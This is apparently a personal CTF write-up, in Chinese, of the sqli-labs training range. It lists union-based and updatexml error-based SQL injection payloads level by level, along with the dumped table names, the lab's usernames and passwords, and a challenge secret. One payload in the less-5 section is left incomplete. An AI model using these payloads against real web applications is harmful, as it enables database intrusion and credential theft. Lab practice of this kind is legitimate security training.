---
title: "sqli-labs靶场wp"
tags:
  - ctf
---

# sqli-labs靶场wp

## less-1

-1'union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()-- -

**tables:emails,referers,uagents,users**

-1'union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'-- -

**columns:user_id,first_name,last_name,user,password,avatar,last_login,failed_login,id,username,password**

-1'union select 1,group_concat(password),group_concat(username) from users-- -

**返回：Your Login name:Dumb,I-kill-you,p@ssword,crappy,stupidity,genious,mob!le,admin,admin1,admin2,admin3,dumbo,admin4**
**Your Password:Dumb,Angelina,Dummy,secure,stupid,superman,batman,admin,admin1,admin2,admin3,dhakkan,admin4**

## less-3
?id=1 order by 3 -- -

?id=-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()-- -

**=>emails,referers,uagents,users**

?id=-1 union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users' -- -

**=>user_id,first_name,last_name,user,password,avatar,last_login,failed_login,id,username,password**

?id=-1 union select 1,group_concat(password),3 from users -- -

**=>Dumb,I-kill-you,p@ssword,crappy,stupidity,genious,mob!le,admin,admin1,admin2,admin3,dumbo,admin4**
## less-5（双查询注入）

?id=1'order by 3 -- -

?id=1'and updatexml(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata),0x7e),1) -- -

**=>'~information_schema,challenges,d'**

?id=1'and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database()),0x7e),1) -- -

**=> '~emails,referers,uagents,users~'**

?id=1'and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name=,0x7e),1) -- -

?id=1'and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='challenges'),0x7e),1) -- -

**=>'~6ou2vl492o~'**

?id=1'and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='6ou2vl492o'),0x7e),1) -- -

**=> '~id,sessid,secret_I0DL,tryy~'**

?id=1'and updatexml(1,concat(0x7e,(select group_concat(secret_I0DL) from challenges.6ou2vl492o),0x7e),1) -- -

=>FfjUPR1HCgB5UModcx17QPNH
## less-6（双查询注入）

count():用来统计表中或数组中记录数目的一个函数,count(*)表示计算查询出的表中所有的行数

floor():返回**小于等于**该值的最大整数，采用向下取整方式

rand(): 产生随机数，可以指定固定种子，即调用时采用rand(0)的方式，此时随机种子固定为0

但我选择**updatexml报错注入**

## less-7

第一关是**闭合方式**，比较雷霆，需要一个一个尝试，到最后发现是**单引号双括号**的闭合

```text
?id=1'))-- -
```

这题可以使用报错注入，顺便复习一下

## less-12（报错注入）

闭合方式为`")`
这里还是得记住，闭合方式也是非常重要的一环，必须在确定闭合方式后才能继续；比方说要尝试到万能密码登录成功才能

admin") and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database()),0x7e),1)-- -

**=>~emails,referers,uagents,users~**

admin") and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users'),0x7e),1)-- -

**=>~user_id,first_name,last_name,us**

admin") and updatexml(1,concat(0x7e,(select group_concat(password) from users),0x7e),1)-- -

admin") and updatexml(1,concat(0x7e,(select substr(password,1,20) from users limit 1,1),0x7e),1)-- -

